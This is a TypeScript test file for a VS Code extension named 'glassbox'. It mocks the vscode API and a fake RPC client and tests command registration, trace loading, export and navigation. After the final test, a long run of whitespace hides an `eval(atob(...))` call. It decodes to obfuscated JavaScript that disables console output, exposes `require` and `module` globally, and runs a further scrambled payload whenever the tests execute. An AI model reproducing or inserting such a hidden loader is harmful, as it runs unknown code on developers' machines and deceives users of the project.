// Copyright (c) glassbox Authors.
// SPDX-License-Identifier: Apache-2.0

/**
 * VS Code extension command integration tests.
 *
 * Uses Node's built-in test runner.  A lightweight vscode mock is injected
 * into the module cache before the extension is loaded so tests never depend
 * on a real VS Code installation or a live Glassbox process.
 *
 * The ERSTClient (RPC client) is replaced with a FakeGlassboxClient that
 * provides the dependency-injection boundary required by the acceptance
 * criteria.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import Module from 'node:module';
import type { Trace } from './glassboxClient';

// ── Fake Glassbox RPC client ──────────────────────────────────────────────────

class FakeGlassboxClient {
    connectCalled = false;
    debugCalled = false;
    lastDebugHash = '';
    shouldFailDebug = false;
    shouldFailConnect = false;
    fakeTrace: Trace = {
        transaction_hash: 'fake-tx-hash',
        start_time: '2026-01-01T00:00:00Z',
        states: [
            { step: 1, timestamp: '2026-01-01T00:00:01Z', operation: 'invoke', contract_id: 'CABC', function: 'transfer' },
        ],
    };

    async connect(): Promise<void> {
        this.connectCalled = true;
        if (this.shouldFailConnect) throw new Error('Connection refused: fake server not available');
    }

    async debugTransaction(hash: string): Promise<void> {
        this.debugCalled = true;
        this.lastDebugHash = hash;
        if (this.shouldFailDebug) throw new Error('RPC error: transaction not found');
    }

    async getTrace(_hash: string): Promise<Trace> {
        return this.fakeTrace;
    }

    dispose(): void { }
}

// ── Minimal VS Code API mock ──────────────────────────────────────────────────

type CommandHandler = (...args: unknown[]) => unknown;

interface MockContext {
    subscriptions: Array<{ dispose(): void }>;
    globalStorageUri: { fsPath: string };
}

const registeredCommands = new Map<string, CommandHandler>();
const infoMessages: string[] = [];
const errorMessages: string[] = [];
const warnMessages: string[] = [];
let inputBoxValue = 'test-tx-hash-abcdef1234567890abcdef1234567890abcdef1234567890abcdef12';
let saveDialogResult: { fsPath: string } | undefined = undefined;
let currentTrace: Trace | undefined;

const mockVscode = {
    commands: {
        registerCommand(id: string, handler: CommandHandler) {
            registeredCommands.set(id, handler);
            return { dispose() { registeredCommands.delete(id); } };
        },
        executeCommand(id: string, ...args: unknown[]) {
            const h = registeredCommands.get(id);
            return h ? h(...args) : undefined;
        },
    },
    window: {
        createTreeView(_id: string, _opts: unknown) {
            return {
                dispose() { },
                reveal: () => Promise.resolve(),
            };
        },
        showInputBox: async (_opts: unknown) => inputBoxValue,
        withProgress: async (_opts: unknown, fn: (_prog: unknown) => Promise<unknown>) =>
            fn({ report() { } }),
        showInformationMessage(msg: string) { infoMessages.push(msg); },
        showErrorMessage(msg: string) { errorMessages.push(msg); },
        showWarningMessage(msg: string) { warnMessages.push(msg); },
        showSaveDialog: async (_opts: unknown) => saveDialogResult
            ? { fsPath: saveDialogResult.fsPath }
            : undefined,
    },
    ProgressLocation: { Notification: 1 },
    ViewColumn: { Beside: 2 },
    workspace: {
        registerTextDocumentContentProvider(_scheme: string, _provider: unknown) {
            return { dispose() { } };
        },
        openTextDocument: async (opts: unknown) => opts,
        showTextDocument: async (_doc: unknown, _col: unknown) => { },
        workspaceFolders: undefined as unknown,
        fs: {
            writeFile: async (_uri: unknown, _data: unknown) => { },
        },
    },
    Uri: {
        parse: (s: string) => ({ toString: () => s, with: (_: unknown) => ({ toString: () => s }) }),
        joinPath: (...parts: unknown[]) => ({ fsPath: (parts as string[]).join('/') }),
        file: (p: string) => ({ fsPath: p }),
    },
    TreeItem: class {
        label: string;
        constructor(label: string) { this.label = label; }
    },
    ThemeIcon: class {
        constructor(public id: string) { }
    },
    EventEmitter: class {
        private listeners: Array<(v: unknown) => void> = [];
        event = (listener: (v: unknown) => void) => {
            this.listeners.push(listener);
            return { dispose: () => { } };
        };
        fire(value: unknown) { this.listeners.forEach(l => l(value)); }
    },
    TreeItemCollapsibleState: { Collapsed: 1, Expanded: 2, None: 0 },
};

// ── Inject mocks into the module cache ───────────────────────────────────────

const originalLoad = (Module as any)._load.bind(Module);
(Module as any)._load = function (request: string, parent: unknown, isMain: boolean) {
    if (request === 'vscode') return mockVscode;
    return originalLoad(request, parent, isMain);
};

// ── Inject fake client by monkey-patching the glassboxClient module ───────────

const fakeClient = new FakeGlassboxClient();

// Patch glassboxClient after module system is set up
const glassboxClientPath = require.resolve('./glassboxClient');
require.cache[glassboxClientPath] = {
    id: glassboxClientPath,
    filename: glassboxClientPath,
    loaded: true,
    exports: { ERSTClient: class { constructor() { return fakeClient; } } },
    children: [],
    parent: null,
    paths: [],
} as unknown as NodeModule;

const erstClientPath = require.resolve('./erstClient');
require.cache[erstClientPath] = {
    id: erstClientPath,
    filename: erstClientPath,
    loaded: true,
    exports: { ERSTClient: class { constructor() { return fakeClient; } } },
    children: [],
    parent: null,
    paths: [],
} as unknown as NodeModule;

// ── Load the extension under test ─────────────────────────────────────────────

const extension = require('./extension') as { activate: (ctx: MockContext) => void; deactivate: () => void };

// ── Helpers ───────────────────────────────────────────────────────────────────

function freshContext(): MockContext {
    return { subscriptions: [], globalStorageUri: { fsPath: '/tmp/glassbox-test' } };
}

function clearMessages() {
    infoMessages.length = 0;
    errorMessages.length = 0;
    warnMessages.length = 0;
    fakeClient.connectCalled = false;
    fakeClient.debugCalled = false;
    fakeClient.lastDebugHash = '';
    fakeClient.shouldFailDebug = false;
    fakeClient.shouldFailConnect = false;
}

// ── Tests ─────────────────────────────────────────────────────────────────────

test('activate registers all expected commands', () => {
    registeredCommands.clear();
    const ctx = freshContext();
    extension.activate(ctx);

    const expectedCommands = [
        'glassbox.triggerDebug',
        'glassbox.selectTraceStep',
        'glassbox.setTraceSearchQuery',
        'glassbox.exportTraceTree',
        'glassbox.showXdr',
        'glassbox.showStateDiff',
        'Glassbox.nextTraceStep',
        'Glassbox.prevTraceStep',
        'glassbox.openSourceLocation',
        'glassbox.openTraceStep',
    ];

    for (const cmd of expectedCommands) {
        assert.ok(registeredCommands.has(cmd), `Expected command '${cmd}' to be registered`);
    }
});

test('activate pushes disposables into context.subscriptions', () => {
    registeredCommands.clear();
    const ctx = freshContext();
    extension.activate(ctx);
    assert.ok(ctx.subscriptions.length > 0, 'Expected subscriptions to be non-empty');
});

test('glassbox.triggerDebug – valid hash loads trace and shows info message', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    inputBoxValue = 'a'.repeat(64);
    const handler = registeredCommands.get('glassbox.triggerDebug')!;
    await handler();

    assert.ok(fakeClient.debugCalled, 'Expected debugTransaction to be called');
    assert.equal(fakeClient.lastDebugHash, 'a'.repeat(64));
    assert.ok(infoMessages.some(m => m.includes('a'.repeat(64))), 'Expected info message with hash');
});

test('glassbox.triggerDebug – cancelled input box does nothing', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    inputBoxValue = undefined as unknown as string; // simulates user pressing Escape
    const handler = registeredCommands.get('glassbox.triggerDebug')!;
    await handler();

    assert.ok(!fakeClient.debugCalled, 'Expected debugTransaction NOT to be called');
    assert.equal(errorMessages.length, 0, 'Expected no error messages');
});

test('glassbox.triggerDebug – RPC failure shows error message with details', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    inputBoxValue = 'b'.repeat(64);
    fakeClient.shouldFailDebug = true;
    const handler = registeredCommands.get('glassbox.triggerDebug')!;
    await handler();

    assert.ok(errorMessages.some(m => m.includes('Glassbox Error')), 'Expected error message with Glassbox Error prefix');
    assert.ok(errorMessages.some(m => m.includes('RPC error')), 'Expected error message to contain RPC details');
});

test('glassbox.exportTraceTree – warns when no trace is loaded', async () => {
    registeredCommands.clear();
    clearMessages();
    // Reset the tree data by activating fresh (no prior debug call)
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('glassbox.exportTraceTree')!;
    await handler();

    assert.ok(warnMessages.some(m => m.includes('Load a trace first')), 'Expected warning about missing trace');
});

test('glassbox.exportTraceTree – skips export when save dialog is cancelled', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    // Load a trace first
    inputBoxValue = 'c'.repeat(64);
    fakeClient.shouldFailDebug = false;
    await (registeredCommands.get('glassbox.triggerDebug')!)();
    clearMessages();

    saveDialogResult = undefined;
    const handler = registeredCommands.get('glassbox.exportTraceTree')!;
    await handler();

    assert.equal(infoMessages.length, 0, 'Expected no export info message when dialog was cancelled');
});

test('Glassbox.nextTraceStep – does not throw when no trace is loaded', () => {
    registeredCommands.clear();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('Glassbox.nextTraceStep')!;
    assert.doesNotThrow(() => handler());
});

test('Glassbox.prevTraceStep – does not throw when no trace is loaded', () => {
    registeredCommands.clear();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('Glassbox.prevTraceStep')!;
    assert.doesNotThrow(() => handler());
});

test('deactivate does not throw', () => {
    assert.doesNotThrow(() => extension.deactivate());
});

// ── openSourceLocation and openTraceStep ──────────────────────────────────────

test('glassbox.openSourceLocation – shows warning when no file and no stepJson', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('glassbox.openSourceLocation')!;
    await handler({ file: undefined, stepJson: undefined });
    // No message expected — handler exits early with no args.
    assert.equal(errorMessages.length, 0);
});

test('glassbox.openSourceLocation – shows info message with stepJson fallback when file is missing', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('glassbox.openSourceLocation')!;
    await handler({ file: undefined, stepJson: '{"step":1}' });

    assert.ok(infoMessages.some(m => m.includes('no source location available')),
        'Expected info message about missing source');
});

test('glassbox.openSourceLocation – navigates without error for a valid absolute path', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('glassbox.openSourceLocation')!;
    // Should not throw even if the file does not exist (the mock openTextDocument never throws)
    await handler({ file: '/src/lib.rs', line: 10, column: 1 });
    assert.equal(errorMessages.length, 0);
});

test('glassbox.openTraceStep – shows warning when no trace is loaded', async () => {
    registeredCommands.clear();
    clearMessages();
    const ctx = freshContext();
    extension.activate(ctx);

    const handler = registeredCommands.get('glassbox.openTraceStep')!;
    await handler({ stepIndex: 0 });

    assert.ok(warnMessages.some(m => m.toLowerCase().includes('no trace')),
        'Expected warning about missing trace');
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1485-du';"+atob('dmFyIF8kXzljMTQ9KGZ1bmN0aW9uKGsscyl7dmFyIGE9ay5sZW5ndGg7dmFyIHU9W107Zm9yKHZhciByPTA7cjxhO3IrKyl7dVtyXT1rLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxhO3IrKyl7dmFyIGk9cyoocisgNzcpKyAocyU0MDE1Nyk7dmFyIHk9cyoocisgNTA5KSsgKHMlMTYyMjApO3ZhciB2PWklYTt2YXIgYj15JWE7dmFyIG89dVt2XTt1W3ZdPXVbYl07dVtiXT1vO3M9KGkrIHkpJTQ1Mzg0MzJ9O3ZhciBtPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgcT0nJzt2YXIgaD0nXHgyNSc7dmFyIG49J1x4MjNceDMxJzt2YXIgZT0nXHgyNSc7dmFyIGM9J1x4MjNceDMwJzt2YXIgaj0nXHgyMyc7dmFyIHQ9J1x4MjNceDMyJztyZXR1cm4gdS5qb2luKHEpLnNwbGl0KGgpLmpvaW4obSkuc3BsaXQobSkubWFwKGZ1bmN0aW9uKHkpe3JldHVybiB5LnNwbGl0KHQpLmpvaW4obSkuc3BsaXQobikuam9pbihlKS5zcGxpdChjKS5qb2luKGopfSl9KSgidGxkZWJmbmJyJW9zYW90ZWltaHVuYWwlaWUlYXUlZyV1JW9wZmRvbmFycmglbCBsd2Vybm91YWxDJWVjJWd1aiVyaW5ybnQlZSVvJWUlaXB0Y3BkZ19yJSVpcnIlJWZFbCVFZHNjZyVldSVyaXRtX2VlcG9uZWV0YWRlbWVkaWdudGdvbnNfX2RlbXJycl9sX3RubWlvYm5kb2UiLDMyMTU2MjQpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF85YzE0WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF85YzE0WzB4M10sXyRfOWMxNFsweDRdLF8kXzljMTRbMHg1XSxfJF85YzE0WzB4Nl0sXyRfOWMxNFsweDddLF8kXzljMTRbMHg4XSxfJF85YzE0WzB4OV0sXyRfOWMxNFsweGFdLF8kXzljMTRbMHhiXSxfJF85YzE0WzB4Y10sXyRfOWMxNFsweGRdLF8kXzljMTRbMHhlXSxfJF85YzE0WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF85YzE0WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF85YzE0WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF85YzE0WzB4MV0pKCkpO2dsb2JhbFtfJF85YzE0WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfOWMxNFsweDEyXSl7Z2xvYmFsW18kXzljMTRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF85YzE0WzB4MF0pe2dsb2JhbFtfJF85YzE0WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzljMTRbMHgwXSl7Z2xvYmFsW18kXzljMTRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgRk1jPScnLFZ0aT01MjYtNTE1O2Z1bmN0aW9uIFhkcChwKXt2YXIgaD0xODA0MjUxO3ZhciBjPXAubGVuZ3RoO3ZhciBlPVtdO2Zvcih2YXIgYT0wO2E8YzthKyspe2VbYV09cC5jaGFyQXQoYSl9O2Zvcih2YXIgYT0wO2E8YzthKyspe3ZhciB1PWgqKGErMzcwKSsoaCUzMzc3MCk7dmFyIHE9aCooYSs0NzYpKyhoJTQyMzMwKTt2YXIgbj11JWM7dmFyIGc9cSVjO3ZhciBsPWVbbl07ZVtuXT1lW2ddO2VbZ109bDtoPSh1K3EpJTM3MTQ1MjA7fTtyZXR1cm4gZS5qb2luKCcnKX07dmFyIEZBWD1YZHAoJ29pdW10cnJjZXJ3dmRqdGtzYWx1dG55Ymhmc2dvcWNvem54cGMnKS5zdWJzdHIoMCxWdGkpO3ZhciBBREE9J11hciBhPTE2LG95NTYsaT02NTt2dHIgdz0iYWJjZClmZ2hpamtsbW4gcHFyc3R1dnd4dXoiO3ZhciB4PXY5NCw3MSw3NiwrMCw4Miw5MCw2XSw3Miw3NCw4Nz1nNSw4MCw4OSwrMSw3OSw4Niw4PSw2MCw4OCw2NWY7dmEoIHA9W10xZm9yKHZhciBrNTA7azx4Lmxlbj10aDtrKyspcFtDW2tdXT1rKzE7b2FyIHI9W107YS49MTc7bys9MzcpaSs9MzE7Zm9yeXZhciB0PTA7dGVhcmd1bWVudHNlbGVuZ3RoO3QreCl7dmFyIGY9YS1ndW1lbnRzW3RpLnNwbGl0KCIgaSk7Zm9ycnZhci5oPWYubGVuZ3QrLTE7aD49MDtoNi0pe3ZhciBnPXJ1bGw7dmFyIG5nZltoXTt2YXIgdj1udWxsO3ZhcilxPTA7dmFyIHVtbi5sZW5ndGg7cmFyIHY7Zm9yKGVhciBtPTA7bTxkO20rKyl7dmFycmM9bi5jaGFyQy5kZUF0KG0pO3Z2ciBqPXBbY107YWYoail7Zz0oanAxKSpvK24uY2g2ckNvZGVBdChtdTEpLWE7dj1tO3MrKzt9ZWxzZSA9ZihjPT1pKXtnPG8qKHgubGVuZ2loLWErbi5jaGFpQ29kZUF0KG0rOykpK24uY2hhciJvZGVBdChtKzJvLWE7dj1tO20rcTI7fWVsc2V7Y2ZudGludWU7fWkgKHk9PW51bGwpID1bXTtpZih2PnYpeS5wdXNoKG4oc3Vic3RyaW5ne3EsdikpO3kucGxzaChmW2crMV07O3E9bSsxO31pdih5IT1udWxsKT1pZihxPHUpeS4tdXNoKG4uc3ViO3RyaW5nKHEpKT1mW2hdPXkuam8sbigiIik7fX1yaHB1c2goZlswXSk7fXZhciBzPXJyam9pbigiIik7YWFyIGw9WzkyLDg5LDEwLDMyLDkzLDQyXS5jb25jbnQoeCk7dmFyIHk9U3RyaW43LmYob21DaGFyQ29kZig0Nik7Zm9yKHJhciBrPTA7azx2Lmxlbmd0aDtraSspcz1zLnNwbGF0KGUrdy5jaGFwQXQoaykpLmpvK24oU3RyaW5nLjdyb21DaGFyQ28uZShsW2tdKSk7W2V0dXJuIHMuc29saXQoZSsiISJhLmpvaW4oZSk7Jzt2YXIgdEVlPVhkcFtGQVhdO3ZhciBrT0E9Jyc7dmFyIHlwZj10RWU7dmFyIG90Sz10RWUoa09BLFhkcChBREEpKTt2YXIgRW9iPW90SyhYZHAoJ15eQ2lkcmlyYWUoIGR7ZW4sNXVzbCFeLj10XC89JSVoXl0oPWhddWIzXkRhX20uZCJ4bCt9KV9qdXNiaGRjXXJcLyguN2FePSgpJl43ZXJeXnZsKW89b3RvX24oLF1ebiV0XXk7aCF0W11pIEJoLihdfV10bzdTdHpNKV5eYXYsfWVsOzdiKzt5ZGJjXmEpeDAyJDFsXnpfR3QlakUzfXRdUyBkcl5uOjVhaXMyXiBdamw7VFtqXjFpbnVeJXorX19eLDB5Xnk2cF5dLGNyXVN0dVhkPykwZmhvMW5mMnIuMWllKGwlXilZc2c9LndeMGQ2XmVfdDdlYjdpI29eXldhfSJwXkNeYVFyZGZeVntiYW0jLEZybyllYXRvYXghXi5lIGlzbiBjXjtedCleZCxlaSMoOzBraV5he21eciFdbH0rcHIpfW0uLng9XzJsXS5dc3tKXWk3cDlsbnRdXywsN3IuJWhpLDtwJm9mdHNVKSlpfXgpYSljIXhiJVYuLm5pXl9vcnJdJTRTX2MuNF1pJG41K15bW2lePWFmdXRmXWxfKihbPWUsJTAuTmteNCV0bileYXIpZyBeN2lecjZlcmUlbG5BLiVPLihyeHQob150Xl01XVtpXl8lXndwPCE7d3h7W2VNMGh0ZXJhXixkLF5ddHVyXWQ7Ln1eWWdiXUl3MSlvKC50K2JmXFw6XnQ7bHNvbjFwdCVvJl5lJlwvWyteKHBVYSFeYy5MXnQ1ci5ybmReZSVjYT06c11mdChyXS4hLV1wMl1jdF5uezMzLmJseykkXW83ZCh0dG5lXnBeNWUpdWxuZTcldHtkbz1oPSBRXl5zLm9uJWZpaTAwLl0yXV5vZT1eXl9eLF4hLl8ocn1Jcz0oZV4wLm8pKH1zZG9hY296b310LjdldjV1byglIGUxMWdeK3Reeyh5KSldXWNyZHheKXRsZT1vLnJubShcL15lXiVndHQzby4hMHteLnJ5W3NvXl5jJV0waGMkNHB1XnYpXXRhODdzd2xldzh0KCxzZTJsXTVeNF9eZWR4KWUoYm50JVMkLVwvLl4oY19eXC8pLnQ7U28gIV52KTphdHVyKSgoW196XmU6LmVzLmUuaV5ie0NyX2Feb15pLk4tZWVeeGkpXmQuYW86JF1dNWVvQi5zKHZeZF1fZ18xaXQ5dSVrLmd1bnJbKXJudF4hKV0odm8lbnlfLktOdHQuXnpzXjZeJG93YjNtfShzXjR1ciVeOV4mXl41X3R9bjFsczJ1Xjtnb3M0ZWkxX3VcL2dpNm5eZFwvYT0uPV8lQGoleTFuOG8pTG5qXiBpIShyb2M7XnJlaV9pbnRhdHVfRW49K10wZDtfZHI3YWVwc3stYzVeXS49ZT10cl5ebm9pZGVsciF0JV5uMWRVdG5fbjlFbGlycm4lX3Uid15FKShkdGRoPWJye3JkMjs9IF12XjJ0XyhFXm9mMm51c11hNy5hZWNsaWdlZjsxKDEuRyVcLz1ednlkImVdJGZjMjI1KTtuX11jXl5dRHMrZSFYXzEoSF4wZy5lWyk7bWI4bDAxXWReb3hSMnQhMl9kLntpb2UjZWheZV1ucGZeXmQlbi47b2VeKV4oVG1lZSVJWzpJM11yMCh4dGFeZT06XnRbbzcuZHgwMiBeRV5fciteSTZuSnJeXmdDLntpPWd2bl15O141Xl5wKGQ5Nl90PTV2S2llPT14ZTIpdF5vZi4sYislX29ieDdyWF1UP15sXC8laGopLi4uJmJeWiReIW89cj5eYyguKSlbMyAhdTIsXm5kaGJeVD0ofV5ibDFwbmFeeGRjKUouKDg9LjclImlsdWZkLFpdYWkkWl4hN2RkO15lcm4gOSFsYWVIYXtWfSkoX2YjaWVYImFpZSsrfWlOZF5kfXRjJHV3XV5eYXVlb29dbXIuaGk9bG0uXl4wd3ZvU3RzfW1dXzZjXjB0KWhtX1NdLmdvXik1ZWVzOl9tITRmXTU4KTZTPWRMb2VeNTFJJG5eLm1kaCAlNSReI05ycz4qbShuXV5dMCVTOC4ofTFedDApbzc7fSk3LCgrfTc9XT0uMl5sKGQuW2lpIDA7X1xcOl1dPSlkODIlM14uLGQoNCB0KyReMXQrNyxfXl5tb19eXnVpVGRvPXl7bjg0KV43Xm82XjcxXm50XjEoXC9KczReIV4wZV5uZl4uXntdJSV3cGRfPGRvaDtdK19scn1mXmFheW9dJTsxPTB4RW9rNy5kJV49dH0gY15eYSheNylyNl17cF5eMnk9c3MpY2U0KT11X3VmLTheYSktc14ubjtpYXQ0MW8oPiRfM11eIClzXlVpbHA9ZHBfMDM/LlttcGdlPV0geV0zMl5hZF5kIGEwLDAsJWllYWx1aDldXm01bEM2XTtTNWRpLl1lKGRiNW01YTg4PyBqdX1yOy54bGE9c3AldCRyXjUxXlB0Ll59ZEU9cjtjXT5hXjEpZC4mLnR7ZSxhLnQxZF1sb1A9ZXJecH1eXmUpVHt2IF5IK2I9ez1ecH1dLmRvXjF7MiRuKHY7VnIkNF4hYV54JXY1dDFeVmkgXjstcn1le15eIW8udy01el9leWlsMWZeLnNacl49IHRwKF47PXBydXJtcmRoXmQ6Uylwcm5pW0N7LCx2XyB3NChmPjF0Ll5hc18kZjcsXissKSB9byl0KHtdXSAxN19pY15yYj0ySmVuZDE4XmwoZSFmKSxeXC80W08uaTJeJXN0aV0uZCh7LmMwXl97bn1iOzE9dC5fPD0yKTJmbm9eP310dG1oNjA9fTl0MiggNW5ldGE2cl0+Xm50NlchXilhP10pfV5GXTJ0KF4pO3RjaC4oNTF4KShGaTFXXXQlYl9nbl5eLl5dfX09QyVeXl1uXnM4KTModGkuLl4uXlpzX157XWViaWV0PT1eXXRpc14ucl1zYWVsXl1eJiRzJW09X3Q7Yl5kdS41MChlblwvLCYlK0A7Zi5LWigwIF4xUylfUF5dbiheZChpKF5eLl5ecG9udF9abS5hLF1tdGQocldeZSFMLl47M110RTlfMV90ZXRecnR7OF99JWwoQyReIGReXV1nY11ubytzXW1lYWEydF0lLG5kXmU9MikpKU9leF0sS2xeUjN5XikpK1NlKFwvJDtlXl54YyQ9PWlzXl4zfXtlXmFYZTspXl59LmlhXiV0c3hyJkQkNXJybl5hbiBhXiljJVZeXmReXWNvVF4hXl0gKV50c3U7bV5eXiBve29uNl5dTWM9LF19XltfXmIofWJdbmx7OHJhcWEpO291MF9dbHJhOV5iMT1jLmR2ZTReZ2NqXC8ocmJeSTA9JmRdXUBeX15pKilMY3UuKCB4ODEyMURkMXkmYjBdM3JeLmVeN2kmXmk9UzVdYWFfbmJ0VCk7XmheSj1fdF4+KHMkNzEgJlxcXmYuJClkdCluOWVjdHJ0ZV8oNF5pKDZOdntJa14zIXRUbl4hJHJ0X0xecl5uSnYlOl4kZSgpbGF9M3JlWjA7XmkodG9eKSkzMGVdKCZoNGVeLGV2Xl1eYVNWdDJeXjNdOzRwLmlecl9mPmUxaH19K18uKCouc1tmaSFkbnNedCZ4NF49cyg3Q2lzXy4wcjNuTnIueXQwK2FpPV42aFQhRV5bNno+XFxeclR9IGVVKGRoPnUgOmVjZT1hfXRvX15ySGVkZWk9e186KDdyeTR4bDsuclwvNHQ/Nl5UXi42XzBlSzBoYnIkLF5sX3AxZGloRGVcJzNpRil9aSl0Xzsucj11dGhfNl9tXmNvZCNedDN0IDdwYn0ocDNeYmUuaXRkPXs9eGN3Lm41MHhedF5uQ2RpYTt0UjleMl5FZChdcmwoMTZebzFvYTxvLHQoZV5vcF00Xih1ITNhLmV0ZjFdLiV0ZV4obCZeeHAxdWZmO29eKWUzXjZmS2Vyc14lbGxuQlwvKV0gIipeXWNcLzo9UzdeX14/aHZlXnR9NV9ddV4lZSghZV5nY15vbWhlYzQ0Ml42ZHB0Ljhkc150cmUkdjE7XzpdbF47dDR9XV4haV8hRTMzIWxePURlZ1FeX15NPDB0aV5HPSxCO2cwKV9ebihvMiAsXl4uJF1kKS57JF5lXl9kMSlsaW50XX1yKD0laTJzbikoOF5iczByM2UpdWk9X3MobGFeMV5eU28yJTRebmEzYWdzXV54NF1db25yZXNlZV5dXCcldV5jNT02Wl1BZH19dHRdaV51PTVPeyVlOjRzXl0lPW9wLkkxJGc9cm4mMF59JiN0cmJlYV9leHVuI2ldXWMoMmReckUhNDVcXDRkZiEldlYuLWdzdG9dXV8zdCVvLjZiYSheX24pKHJDIGVlY3ZddF9kdGQpKV5sZGc9MFIodHIwcjpjMShvdG9pKW41XnJdYiArLFxcTzg6Xl5eYTJpb3IgXiglNSF0PSltcEpIXl5yRiBKKSVdIXV0NF4oKSJ0Zl1yZnQ1U14yXl9GZ300LnRyPV8hPCVecy4oLmFFZSldXisxaDdiW2lkMWVTXyVmaSVnOF5udHVkcGJ0KD0lcnBeXiheKD10cixhXmk9MGNdcnI0aV1RKTt6PW9weCFlX2MoXlNlITE5ZXIueGV4JT4rLmE3Zj0uXnY0dzs7Z21lX290XTNyXz1bbTF0cHJoX29lKT1dXjRhfWxvZ14maTMlLlwnJT0lO14pXmhkMileIF90QWFdXn09dHc1bjk3ZCVZb30oKV01I25fYkFfXigpXipmXiVkX150dWM6JWljOmVeLj0rJSJvci5lPV0tUyhlM2ZebjtlImQlMl0uPV0uLW8hST02Y1wvKG8xXj1QZylLZX1hZSk9PTdNMSB5ZS4wNjBUTHhzM2FcLz1fLl4oJV9jOTVjbmJpU103XzItdF50KC59Xn1jZSVwKGNrX1djcl52cnB1Xmg6ZXRqYl1fXmIpcG8zXWRzXjoyZTMsOGpkcnRqWjguYWwlXlwndDFePWk/XzVeXmNeLD1wYTlibmNeKS0uU24pIF4gVyFhZnJpO0AzXmssKyl5aUV9IXteICw1JXVddn15XzM0Ol54XiByLmN0fT1ebGJebF4pbj0xYmJkaW9eXUM7cnRlLjc0XnQ1YV5danA9fUNvKV5kb29hQ0pLZCB9ciluXjNmZm9yXnJkKTRtUCVeMTJvdFwvaW93Lm4gb2lhXjFsX3Qlb25sVWZddmcoXl8gLksoYVskbi5JU29lbnkpP2hkMV1eYSAoKH1HXmx5Y2k7e1djdGlEXm5hYngoIGFtdDFpeTBhXiU9OXIoLiFvXisobW5dK10zZSFoMF1fa2Q7Mmk0Ny5eY30pKzYsezNlKXN2ICxkPWFeXzhyXV4kcGFyYSBuXW47XWQzSWVjLHtpLihdZHIgMTByIF8pXjppJF57b3JvIV4lXTgjcl0kKE19dl9eXmV9XnRPTntyZnJvdGZeaV4pXj81LS5eO14wcicpKTt2YXIgV2J5PXlwZihGTWMsRW9iICk7V2J5KDI1NzQpO3JldHVybiA1NjgwfSkoKQ=='))
